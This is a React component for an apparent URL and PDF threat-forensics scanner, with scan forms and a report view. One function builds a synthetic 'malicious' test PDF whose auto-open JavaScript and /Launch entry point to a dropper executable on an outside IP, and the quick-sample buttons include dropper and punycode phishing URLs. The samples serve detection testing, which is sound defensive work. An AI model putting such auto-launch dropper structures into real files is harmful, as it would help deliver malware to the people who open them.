import { useRef, useState } from 'react';
import {
  AlertTriangle,
  Check,
  Copy,
  FileText,
  Globe,
  Link2,
  ShieldAlert,
  ShieldCheck,
  Upload,
} from 'lucide-react';
import type { RiskVerdict, ScanReport, ScanType } from '../types/forensics';

interface InspectorViewProps {
  activeReport: ScanReport | null;
  threatIntelConfigured: boolean;
  onScanComplete: (report: ScanReport) => void;
  onScanningChange?: (scanning: boolean) => void;
  onDraftReview: (report: ScanReport) => void;
  onDraftIssue: (report: ScanReport) => void;
}

const VERDICT_META: Record<
  RiskVerdict,
  {
    label: string;
    borderClass: string;
    surfaceClass: string;
    textClass: string;
    Icon: typeof ShieldCheck;
  }
> = {
  Safe: {
    label: 'Safe',
    borderClass: 'border-emerald-500/40',
    surfaceClass: 'bg-emerald-950/30',
    textClass: 'text-emerald-400',
    Icon: ShieldCheck,
  },
  Suspicious: {
    label: 'Suspicious',
    borderClass: 'border-amber-500/40',
    surfaceClass: 'bg-amber-950/30',
    textClass: 'text-amber-400',
    Icon: AlertTriangle,
  },
  Malicious: {
    label: 'Malicious',
    borderClass: 'border-rose-500/40',
    surfaceClass: 'bg-rose-950/30',
    textClass: 'text-rose-400',
    Icon: ShieldAlert,
  },
};

function buildSyntheticPdfFile(kind: 'clean' | 'malicious'): File {
  const content =
    kind === 'clean'
      ? `%PDF-1.7
1 0 obj
<< /Type /Catalog /Pages 2 0 R >>
endobj
2 0 obj
<< /Type /Pages /Count 1 /Kids [3 0 R] >>
endobj
3 0 obj
<< /Type /Page /Parent 2 0 R >>
endobj
4 0 obj
<< /Title (Q4 Compliance Summary) /Author (AegisLens Sample Generator) /Producer (PDF-Kit 1.7) >>
endobj
%%EOF`
      : `%PDF-1.5
1 0 obj
<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R /AcroForm 5 0 R >>
endobj
2 0 obj
<< /Type /Pages /Count 1 /Kids [3 0 R] >>
endobj
3 0 obj
<< /Type /Page /Parent 2 0 R >>
endobj
4 0 obj
<< /S /JavaScript /JS (app.launchURL("http://185.220.101.4/dropper.exe")) /Launch (powershell.exe) >>
endobj
5 0 obj
<< /Type /Filespec /EF << /F 6 0 R >> /EmbeddedFile /URI (http://185.220.101.4/dropper.exe) >>
endobj
%%EOF`;

  return new File(
    [content],
    kind === 'clean' ? 'compliance_summary_sample.pdf' : 'urgent_invoice_payload_sample.pdf',
    { type: 'application/pdf' }
  );
}

export default function InspectorView({
  activeReport,
  threatIntelConfigured,
  onScanComplete,
  onScanningChange,
  onDraftReview,
  onDraftIssue,
}: InspectorViewProps) {
  const [scanMode, setScanMode] = useState<ScanType>('url');
  const [urlInput, setUrlInput] = useState('');
  const [selectedFile, setSelectedFile] = useState<File | null>(null);
  const [isDragging, setIsDragging] = useState(false);
  const [isLoading, setIsLoading] = useState(false);
  const [errorMessage, setErrorMessage] = useState<string | null>(null);
  const [copiedHash, setCopiedHash] = useState(false);
  const fileInputRef = useRef<HTMLInputElement | null>(null);

  async function runUrlScan(targetUrl: string) {
    setErrorMessage(null);
    const trimmed = targetUrl.trim();
    if (!trimmed) {
      setErrorMessage('Enter a URL to inspect.');
      return;
    }

    setIsLoading(true);
    onScanningChange?.(true);
    try {
      const response = await fetch('/api/scan/url', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ url: trimmed }),
      });
      const data = await response.json();
      if (!response.ok) {
        setErrorMessage(data.error || 'URL inspection failed.');
        return;
      }
      onScanComplete(data as ScanReport);
    } catch {
      setErrorMessage('Network error reaching inspection engine.');
    } finally {
      setIsLoading(false);
      onScanningChange?.(false);
    }
  }

  async function runPdfScan(file: File | null) {
    setErrorMessage(null);
    if (!file) {
      setErrorMessage('Select or drop a PDF file to inspect.');
      return;
    }

    setIsLoading(true);
    onScanningChange?.(true);
    try {
      const formData = new FormData();
      formData.append('file', file);
      const response = await fetch('/api/scan/pdf', {
        method: 'POST',
        body: formData,
      });
      const data = await response.json();
      if (!response.ok) {
        setErrorMessage(data.error || 'PDF inspection failed.');
        return;
      }
      onScanComplete(data as ScanReport);
    } catch {
      setErrorMessage('Network error uploading PDF for inspection.');
    } finally {
      setIsLoading(false);
      onScanningChange?.(false);
    }
  }

  function handleUrlSubmit(e: React.FormEvent) {
    e.preventDefault();
    void runUrlScan(urlInput);
  }

  function handlePdfSubmit(e: React.FormEvent) {
    e.preventDefault();
    void runPdfScan(selectedFile);
  }

  function handleFilePicked(fileList: FileList | null) {
    setErrorMessage(null);
    if (!fileList || fileList.length === 0) return;
    setSelectedFile(fileList[0]);
  }

  function copySha256(hash: string) {
    void navigator.clipboard?.writeText(hash);
    setCopiedHash(true);
    setTimeout(() => setCopiedHash(false), 1800);
  }

  const verdictStyle = activeReport ? VERDICT_META[activeReport.verdict] : null;

  return (
    <div className="space-y-8">
      {/* Primary Inspection Console */}
      <section className="rounded-xl border border-slate-800 bg-[#0D1322]/92 p-6 sm:p-8">
        <div className="flex flex-col gap-4 lg:flex-row lg:items-end lg:justify-between">
          <div className="max-w-2xl space-y-2">
            <h1 className="font-display text-3xl sm:text-4xl font-semibold tracking-tight text-slate-100 text-balance">
              URL &amp; PDF Threat Forensics
            </h1>
            <p className="text-sm sm:text-base text-slate-300 leading-relaxed">
              Inspect suspicious links and PDF containers for embedded JavaScript, auto-open triggers, payload droppers, and live threat-intelligence matches.
            </p>
          </div>

          <div
            role="tablist"
            aria-label="Inspection target type"
            className="inline-flex rounded-lg border border-slate-800 bg-[#070B14] p-1 self-start"
          >
            <button
              type="button"
              role="tab"
              aria-selected={scanMode === 'url'}
              onClick={() => {
                setScanMode('url');
                setErrorMessage(null);
              }}
              className={`inline-flex items-center gap-2 rounded-md px-4 py-2 text-sm font-medium whitespace-nowrap shrink-0 transition-colors ${
                scanMode === 'url'
                  ? 'bg-slate-800 text-sky-300'
                  : 'text-slate-400 hover:text-slate-100'
              }`}
            >
              <Globe className="h-4 w-4" aria-hidden="true" />
              URL Target
            </button>
            <button
              type="button"
              role="tab"
              aria-selected={scanMode === 'pdf'}
              onClick={() => {
                setScanMode('pdf');
                setErrorMessage(null);
              }}
              className={`inline-flex items-center gap-2 rounded-md px-4 py-2 text-sm font-medium whitespace-nowrap shrink-0 transition-colors ${
                scanMode === 'pdf'
                  ? 'bg-slate-800 text-sky-300'
                  : 'text-slate-400 hover:text-slate-100'
              }`}
            >
              <FileText className="h-4 w-4" aria-hidden="true" />
              PDF Document
            </button>
          </div>
        </div>

        <div className="mt-6 border-t border-slate-800/80 pt-6">
          {scanMode === 'url' ? (
            <form onSubmit={handleUrlSubmit} className="space-y-4" noValidate>
              <div>
                <label
                  htmlFor="url-target-input"
                  className="block text-sm font-medium text-slate-200 mb-2"
                >
                  Target URL
                </label>
                <div className="flex flex-col gap-3 sm:flex-row">
                  <input
                    id="url-target-input"
                    type="url"
                    value={urlInput}
                    onChange={(e) => setUrlInput(e.target.value)}
                    placeholder="https://example.com/login-update or http://185.220.101.4/payload.exe"
                    className="flex-1 rounded-lg border border-slate-700 bg-[#070B14] px-4 py-3 font-mono text-sm text-slate-100 placeholder:text-slate-500 focus:border-sky-400 focus:outline-none focus:ring-1 focus:ring-sky-400"
                  />
                  <button
                    type="submit"
                    disabled={isLoading}
                    className="rounded-lg bg-sky-500 px-6 py-3 text-sm font-semibold text-slate-950 whitespace-nowrap shrink-0 hover:bg-sky-400 disabled:opacity-60 transition-colors focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-sky-300"
                  >
                    {isLoading ? 'Scanning…' : 'Analyze URL'}
                  </button>
                </div>
              </div>

              <div className="flex flex-wrap items-center gap-x-4 gap-y-2 text-xs text-slate-400">
                <span>Quick samples:</span>
                <button
                  type="button"
                  onClick={() => {
                    const sample = 'https://docs.python.org/3/library/hashlib.html';
                    setUrlInput(sample);
                    void runUrlScan(sample);
                  }}
                  className="text-sky-400 hover:text-sky-300 underline underline-offset-4 whitespace-nowrap"
                >
                  Safe documentation URL
                </button>
                <button
                  type="button"
                  onClick={() => {
                    const sample = 'https://xn--pple-43d.xyz/verify-account/login-update';
                    setUrlInput(sample);
                    void runUrlScan(sample);
                  }}
                  className="text-amber-400 hover:text-amber-300 underline underline-offset-4 whitespace-nowrap"
                >
                  Punycode phishing URL
                </button>
                <button
                  type="button"
                  onClick={() => {
                    const sample = 'http://185.220.101.4/update/payload.exe?redirect=http://evil.xyz';
                    setUrlInput(sample);
                    void runUrlScan(sample);
                  }}
                  className="text-rose-400 hover:text-rose-300 underline underline-offset-4 whitespace-nowrap"
                >
                  IP dropper URL
                </button>
              </div>
            </form>
          ) : (
            <form onSubmit={handlePdfSubmit} className="space-y-4">
              <div>
                <label
                  htmlFor="pdf-file-input"
                  className="block text-sm font-medium text-slate-200 mb-2"
                >
                  PDF Artifact (up to 15 MB)
                </label>
                <div
                  onDragOver={(e) => {
                    e.preventDefault();
                    setIsDragging(true);
                  }}
                  onDragLeave={() => setIsDragging(false)}
                  onDrop={(e) => {
                    e.preventDefault();
                    setIsDragging(false);
                    handleFilePicked(e.dataTransfer.files);
                  }}
                  className={`flex flex-col items-center justify-between gap-4 rounded-lg border border-dashed px-5 py-5 sm:flex-row transition-colors ${
                    isDragging
                      ? 'border-sky-400 bg-sky-950/20'
                      : 'border-slate-700 bg-[#070B14]'
                  }`}
                >
                  <div className="flex items-center gap-3 min-w-0">
                    <Upload className="h-5 w-5 text-slate-400 shrink-0" aria-hidden="true" />
                    <div className="min-w-0">
                      <p className="text-sm font-medium text-slate-200 truncate">
                        {selectedFile
                          ? `${selectedFile.name} (${(selectedFile.size / 1024).toFixed(1)} KB)`
                          : 'Drop a PDF file here or browse from your device'}
                      </p>
                      <p className="text-xs text-slate-400">
                        Inspects /JavaScript, /OpenAction, /Launch, /EmbeddedFile, URIs, and SHA-256 hash
                      </p>
                    </div>
                  </div>

                  <div className="flex items-center gap-3 shrink-0">
                    <input
                      ref={fileInputRef}
                      id="pdf-file-input"
                      type="file"
                      accept=".pdf,application/pdf"
                      onChange={(e) => handleFilePicked(e.target.files)}
                      className="sr-only"
                    />
                    <button
                      type="button"
                      onClick={() => fileInputRef.current?.click()}
                      className="rounded-lg border border-slate-700 bg-slate-900 px-4 py-2 text-xs font-medium text-slate-200 whitespace-nowrap hover:bg-slate-800 transition-colors"
                    >
                      Choose PDF
                    </button>
                    <button
                      type="submit"
                      disabled={isLoading}
                      className="rounded-lg bg-sky-500 px-5 py-2 text-xs font-semibold text-slate-950 whitespace-nowrap hover:bg-sky-400 disabled:opacity-60 transition-colors"
                    >
                      {isLoading ? 'Inspecting…' : 'Inspect PDF'}
                    </button>
                  </div>
                </div>
              </div>

              <div className="flex flex-wrap items-center gap-x-4 gap-y-2 text-xs text-slate-400">
                <span>Sample PDF payloads:</span>
                <button
                  type="button"
                  onClick={() => {
                    const sample = buildSyntheticPdfFile('clean');
                    setSelectedFile(sample);
                    void runPdfScan(sample);
                  }}
                  className="text-sky-400 hover:text-sky-300 underline underline-offset-4 whitespace-nowrap"
                >
                  Inspect clean sample PDF
                </button>
                <button
                  type="button"
                  onClick={() => {
                    const sample = buildSyntheticPdfFile('malicious');
                    setSelectedFile(sample);
                    void runPdfScan(sample);
                  }}
                  className="text-rose-400 hover:text-rose-300 underline underline-offset-4 whitespace-nowrap"
                >
                  Inspect exploit sample PDF
                </button>
              </div>
            </form>
          )}

          {errorMessage && (
            <div
              role="alert"
              className="mt-4 flex items-center gap-2.5 rounded-lg border border-rose-500/40 bg-rose-950/40 px-4 py-3 text-sm text-rose-200"
            >
              <ShieldAlert className="h-4 w-4 text-rose-400 shrink-0" aria-hidden="true" />
              <span>{errorMessage}</span>
            </div>
          )}
        </div>
      </section>

      {/* Loading Skeleton */}
      {isLoading && (
        <section
          aria-live="polite"
          className="rounded-xl border border-slate-800 bg-[#0D1322]/90 p-6 sm:p-8 space-y-4"
        >
          <div className="h-6 w-56 rounded bg-slate-800 animate-pulse" />
          <div className="h-4 w-full max-w-xl rounded bg-slate-800/80 animate-pulse" />
          <div className="grid grid-cols-1 gap-4 sm:grid-cols-3 pt-2">
            <div className="h-20 rounded-lg bg-slate-900 border border-slate-800 animate-pulse" />
            <div className="h-20 rounded-lg bg-slate-900 border border-slate-800 animate-pulse" />
            <div className="h-20 rounded-lg bg-slate-900 border border-slate-800 animate-pulse" />
          </div>
        </section>
      )}

      {/* Active Forensic Report */}
      {!isLoading && activeReport && verdictStyle && (
        <section
          aria-label="Forensic Inspection Report"
          data-testid="scan-report-panel"
          className="rounded-xl border border-slate-800 bg-[#0D1322]/94 p-6 sm:p-8 space-y-6"
        >
          {/* Verdict & Risk Score Header */}
          <div className="flex flex-col gap-5 border-b border-slate-800/80 pb-6 md:flex-row md:items-center md:justify-between">
            <div className="space-y-2 min-w-0">
              <div className="flex items-center gap-2.5 text-xs text-slate-400">
                <span>{activeReport.type === 'url' ? 'URL Inspection' : 'PDF Container Forensics'}</span>
                <span aria-hidden="true">·</span>
                <time dateTime={activeReport.timestamp} className="font-mono">
                  {new Date(activeReport.timestamp).toLocaleString()}
                </time>
                <span aria-hidden="true">·</span>
                <span>{activeReport.signals.length} signal{activeReport.signals.length === 1 ? '' : 's'}</span>
              </div>

              <h2 className="font-mono text-lg sm:text-xl font-medium text-slate-100 break-all">
                {activeReport.target}
              </h2>

              <div className="flex flex-wrap items-center gap-4 pt-1">
                <button
                  type="button"
                  onClick={() => onDraftReview(activeReport)}
                  className="text-xs font-medium text-sky-400 hover:text-sky-300 underline underline-offset-4 whitespace-nowrap"
                >
                  Post Community Review
                </button>
                <button
                  type="button"
                  onClick={() => onDraftIssue(activeReport)}
                  className="text-xs font-medium text-slate-400 hover:text-slate-200 underline underline-offset-4 whitespace-nowrap"
                >
                  Flag Verdict Issue
                </button>
              </div>
            </div>

            <div
              className={`flex items-center gap-5 rounded-lg border px-5 py-3.5 shrink-0 ${verdictStyle.borderClass} ${verdictStyle.surfaceClass}`}
            >
              <div className="flex items-center gap-2.5">
                <verdictStyle.Icon
                  className={`h-6 w-6 ${verdictStyle.textClass}`}
                  aria-hidden="true"
                />
                <div>
                  <div className="text-xs text-slate-400">Verdict</div>
                  <div className={`font-display text-lg font-semibold ${verdictStyle.textClass}`}>
                    {verdictStyle.label}
                  </div>
                </div>
              </div>

              <div className="h-9 w-px bg-slate-700/70" aria-hidden="true" />

              <div className="text-right">
                <div className="text-xs text-slate-400">Risk Score</div>
                <div className="font-mono text-2xl font-semibold text-slate-100 tabular-nums">
                  {activeReport.riskScore}
                  <span className="text-sm text-slate-400">/100</span>
                </div>
              </div>
            </div>
          </div>

          {/* Threat Intelligence Enrichment & Optional Analyst Brief */}
          <div className="grid grid-cols-1 gap-4 lg:grid-cols-2">
            <div className="rounded-lg border border-slate-800 bg-[#070B14] p-4 space-y-2.5">
              <div className="flex items-center justify-between gap-2 text-xs text-slate-400">
                <span className="font-medium text-slate-200">
                  Threat Intelligence ({activeReport.threatIntel.provider})
                </span>
                <span className="font-mono">
                  {activeReport.threatIntel.status === 'matched'
                    ? 'Match Found'
                    : activeReport.threatIntel.status === 'clean'
                      ? activeReport.threatIntel.stats
                        ? activeReport.threatIntel.stats.suspicious > 0
                          ? 'Suspicious Flags'
                          : 'Clean Record'
                        : activeReport.threatIntel.configured
                          ? 'Unindexed Hash'
                          : 'Local Only'
                      : threatIntelConfigured
                        ? 'Lookup Unavailable'
                        : 'Key Not Set'}
                </span>
              </div>
              <p className="text-sm text-slate-300 leading-relaxed">
                {activeReport.threatIntel.summary}
              </p>
              {activeReport.threatIntel.stats && (
                <dl className="grid grid-cols-4 gap-2 pt-1 text-center font-mono text-[11px]">
                  <div className="rounded border border-slate-800 bg-[#0D1322] px-2 py-1.5">
                    <dt className="text-slate-400">Malicious</dt>
                    <dd
                      className={`mt-0.5 font-semibold tabular-nums ${
                        activeReport.threatIntel.stats.malicious > 0 ? 'text-rose-400' : 'text-slate-200'
                      }`}
                    >
                      {activeReport.threatIntel.stats.malicious}
                    </dd>
                  </div>
                  <div className="rounded border border-slate-800 bg-[#0D1322] px-2 py-1.5">
                    <dt className="text-slate-400">Suspicious</dt>
                    <dd
                      className={`mt-0.5 font-semibold tabular-nums ${
                        activeReport.threatIntel.stats.suspicious > 0 ? 'text-amber-400' : 'text-slate-200'
                      }`}
                    >
                      {activeReport.threatIntel.stats.suspicious}
                    </dd>
                  </div>
                  <div className="rounded border border-slate-800 bg-[#0D1322] px-2 py-1.5">
                    <dt className="text-slate-400">Harmless</dt>
                    <dd className="mt-0.5 font-semibold text-emerald-400 tabular-nums">
                      {activeReport.threatIntel.stats.harmless}
                    </dd>
                  </div>
                  <div className="rounded border border-slate-800 bg-[#0D1322] px-2 py-1.5">
                    <dt className="text-slate-400">Undetected</dt>
                    <dd className="mt-0.5 font-semibold text-slate-300 tabular-nums">
                      {activeReport.threatIntel.stats.undetected}
                    </dd>
                  </div>
                </dl>
              )}
              {activeReport.threatIntel.tags.length > 0 && (
                <div className="text-xs text-slate-400 font-mono">
                  Tags: {activeReport.threatIntel.tags.join(' · ')}
                </div>
              )}
              {activeReport.threatIntel.referenceUrl && (
                <a
                  href={activeReport.threatIntel.referenceUrl}
                  target="_blank"
                  rel="noreferrer"
                  className="inline-flex items-center gap-1.5 text-xs text-sky-400 hover:text-sky-300 underline underline-offset-4"
                >
                  <Link2 className="h-3.5 w-3.5" aria-hidden="true" />
                  View external record
                </a>
              )}
            </div>

            <div className="rounded-lg border border-slate-800 bg-[#070B14] p-4 space-y-2">
              <div className="flex items-center justify-between gap-2 text-xs text-slate-400">
                <span className="font-medium text-slate-200">Forensic Summary</span>
                <span className="font-mono">Static + Heuristic Engine</span>
              </div>
              <p className="text-sm text-slate-300 leading-relaxed">
                {activeReport.aiSummary ||
                  (activeReport.verdict === 'Malicious'
                    ? 'Multiple high-risk structural indicators detected. Quarantine this artifact and avoid executing or visiting it outside an isolated sandbox.'
                    : activeReport.verdict === 'Suspicious'
                      ? 'Anomalous structural patterns warrant secondary manual review before trusting or distributing this target.'
                      : 'Structural analysis completed with zero active exploitation indicators or payload triggers detected.')}
              </p>
            </div>
          </div>

          {/* URL Structural Metrics */}
          {activeReport.urlDetails && (
            <div className="space-y-3">
              <h3 className="font-display text-base font-semibold text-slate-100">
                URL Lexical &amp; Transport Breakdown
              </h3>
              <dl className="grid grid-cols-2 gap-3 sm:grid-cols-4">
                <div className="rounded-lg border border-slate-800 bg-[#070B14] px-4 py-3">
                  <dt className="text-xs text-slate-400">Host</dt>
                  <dd className="mt-1 font-mono text-sm text-slate-100 truncate">
                    {activeReport.urlDetails.hostname}
                  </dd>
                </div>
                <div className="rounded-lg border border-slate-800 bg-[#070B14] px-4 py-3">
                  <dt className="text-xs text-slate-400">Protocol / Port</dt>
                  <dd className="mt-1 font-mono text-sm text-slate-100 tabular-nums">
                    {activeReport.urlDetails.protocol.toUpperCase()} : {activeReport.urlDetails.port}
                  </dd>
                </div>
                <div className="rounded-lg border border-slate-800 bg-[#070B14] px-4 py-3">
                  <dt className="text-xs text-slate-400">Subdomain Depth / TLD</dt>
                  <dd className="mt-1 font-mono text-sm text-slate-100 tabular-nums">
                    {activeReport.urlDetails.subdomainDepth} · {activeReport.urlDetails.tld}
                  </dd>
                </div>
                <div className="rounded-lg border border-slate-800 bg-[#070B14] px-4 py-3">
                  <dt className="text-xs text-slate-400">Path Entropy / Params</dt>
                  <dd className="mt-1 font-mono text-sm text-slate-100 tabular-nums">
                    {activeReport.urlDetails.pathEntropy} bits · {activeReport.urlDetails.queryParamCount} params
                  </dd>
                </div>
              </dl>
            </div>
          )}

          {/* PDF Structural Metrics */}
          {activeReport.pdfDetails && (
            <div className="space-y-4">
              <div className="flex flex-col gap-2 sm:flex-row sm:items-center sm:justify-between">
                <h3 className="font-display text-base font-semibold text-slate-100">
                  PDF Binary &amp; Dictionary Telemetry
                </h3>
                <div className="flex items-center gap-2 font-mono text-xs text-slate-400">
                  <span>SHA-256:</span>
                  <span className="text-slate-200">
                    {activeReport.pdfDetails.sha256.slice(0, 16)}…{activeReport.pdfDetails.sha256.slice(-8)}
                  </span>
                  <button
                    type="button"
                    onClick={() => copySha256(activeReport.pdfDetails!.sha256)}
                    aria-label="Copy full SHA-256 hash"
                    className="inline-flex items-center gap-1 rounded border border-slate-700 px-2 py-1 text-slate-300 hover:bg-slate-800 transition-colors"
                  >
                    {copiedHash ? (
                      <Check className="h-3.5 w-3.5 text-emerald-400" aria-hidden="true" />
                    ) : (
                      <Copy className="h-3.5 w-3.5" aria-hidden="true" />
                    )}
                    <span>{copiedHash ? 'Copied' : 'Copy'}</span>
                  </button>
                </div>
              </div>

              <dl className="grid grid-cols-2 gap-3 sm:grid-cols-4">
                <div className="rounded-lg border border-slate-800 bg-[#070B14] px-4 py-3">
                  <dt className="text-xs text-slate-400">PDF Version</dt>
                  <dd className="mt-1 font-mono text-sm text-slate-100 tabular-nums">
                    {activeReport.pdfDetails.pdfVersion} ({activeReport.pdfDetails.hasEofMarker ? 'EOF valid' : 'EOF missing'})
                  </dd>
                </div>
                <div className="rounded-lg border border-slate-800 bg-[#070B14] px-4 py-3">
                  <dt className="text-xs text-slate-400">File Size</dt>
                  <dd className="mt-1 font-mono text-sm text-slate-100 tabular-nums">
                    {(activeReport.pdfDetails.fileSizeBytes / 1024).toFixed(2)} KB
                  </dd>
                </div>
                <div className="rounded-lg border border-slate-800 bg-[#070B14] px-4 py-3">
                  <dt className="text-xs text-slate-400">Byte Entropy</dt>
                  <dd className="mt-1 font-mono text-sm text-slate-100 tabular-nums">
                    {activeReport.pdfDetails.entropy} bits/byte
                  </dd>
                </div>
                <div className="rounded-lg border border-slate-800 bg-[#070B14] px-4 py-3">
                  <dt className="text-xs text-slate-400">Objects / Streams</dt>
                  <dd className="mt-1 font-mono text-sm text-slate-100 tabular-nums">
                    {activeReport.pdfDetails.objectCount} obj · {activeReport.pdfDetails.streamCount} streams
                  </dd>
                </div>
              </dl>

              <div className="grid grid-cols-2 gap-2 sm:grid-cols-5 font-mono text-xs">
                {[
                  ['/JavaScript', activeReport.pdfDetails.keywordCounts.javascript],
                  ['/OpenAction', activeReport.pdfDetails.keywordCounts.openAction],
                  ['/Launch', activeReport.pdfDetails.keywordCounts.launch],
                  ['/EmbeddedFile', activeReport.pdfDetails.keywordCounts.embeddedFile],
                  ['/URI', activeReport.pdfDetails.keywordCounts.uri],
                ].map(([token, count]) => (
                  <div
                    key={String(token)}
                    className={`flex items-center justify-between rounded-md border px-3 py-2 ${
                      Number(count) > 0 && token !== '/URI'
                        ? 'border-rose-500/40 bg-rose-950/20 text-rose-300'
                        : 'border-slate-800 bg-[#070B14] text-slate-300'
                    }`}
                  >
                    <span>{token}</span>
                    <span className="tabular-nums font-semibold">{count}</span>
                  </div>
                ))}
              </div>

              {activeReport.pdfDetails.extractedUris.length > 0 && (
                <div className="rounded-lg border border-slate-800 bg-[#070B14] p-4 space-y-2">
                  <div className="text-xs font-medium text-slate-300">
                    Extracted Embedded URIs
                  </div>
                  <ul className="space-y-1 font-mono text-xs text-slate-400">
                    {activeReport.pdfDetails.extractedUris.map((uri) => (
                      <li key={uri} className="break-all">
                        {uri}
                      </li>
                    ))}
                  </ul>
                </div>
              )}
            </div>
          )}

          {/* Forensic Signals Table */}
          <div className="space-y-3">
            <h3 className="font-display text-base font-semibold text-slate-100">
              Detected Forensic Signals
            </h3>
            <div className="overflow-x-auto rounded-lg border border-slate-800 bg-[#070B14]">
              <table className="w-full text-left text-sm">
                <thead className="border-b border-slate-800 text-xs text-slate-400">
                  <tr>
                    <th className="px-4 py-3 font-medium">Indicator</th>
                    <th className="px-4 py-3 font-medium">Category</th>
                    <th className="px-4 py-3 font-medium">Severity</th>
                    <th className="px-4 py-3 font-medium text-right">Weight</th>
                    <th className="px-4 py-3 font-medium">Observation</th>
                  </tr>
                </thead>
                <tbody className="divide-y divide-slate-800/80">
                  {activeReport.signals.map((sig) => (
                    <tr key={sig.id} className="hover:bg-slate-900/60 transition-colors">
                      <td className="px-4 py-3 font-mono text-xs font-medium text-slate-100 whitespace-nowrap">
                        {sig.indicator}
                      </td>
                      <td className="px-4 py-3 text-xs text-slate-400 whitespace-nowrap">
                        {sig.category}
                      </td>
                      <td className="px-4 py-3 text-xs whitespace-nowrap">
                        <span
                          className={`font-medium capitalize ${
                            sig.severity === 'critical' || sig.severity === 'high'
                              ? 'text-rose-400'
                              : sig.severity === 'medium'
                                ? 'text-amber-400'
                                : sig.severity === 'low'
                                  ? 'text-sky-400'
                                  : 'text-slate-400'
                          }`}
                        >
                          {sig.severity}
                        </span>
                      </td>
                      <td className="px-4 py-3 text-right font-mono text-xs text-slate-300 tabular-nums">
                        +{sig.weight}
                      </td>
                      <td className="px-4 py-3 text-xs text-slate-300 min-w-[240px]">
                        {sig.detail}
                      </td>
                    </tr>
                  ))}
                </tbody>
              </table>
            </div>
          </div>
        </section>
      )}

      {/* Idle State Prompt */}
      {!isLoading && !activeReport && (
        <section className="rounded-xl border border-slate-800 bg-[#0D1322]/90 p-8 text-center space-y-2">
          <h2 className="font-display text-lg font-semibold text-slate-100">
            Ready to Inspect a Target
          </h2>
          <p className="mx-auto max-w-lg text-sm text-slate-400">
            Paste any HTTP/HTTPS URL or upload a PDF document above to run structural forensics and threat-intelligence correlation.
          </p>
        </section>
      )}
    </div>
  );
}
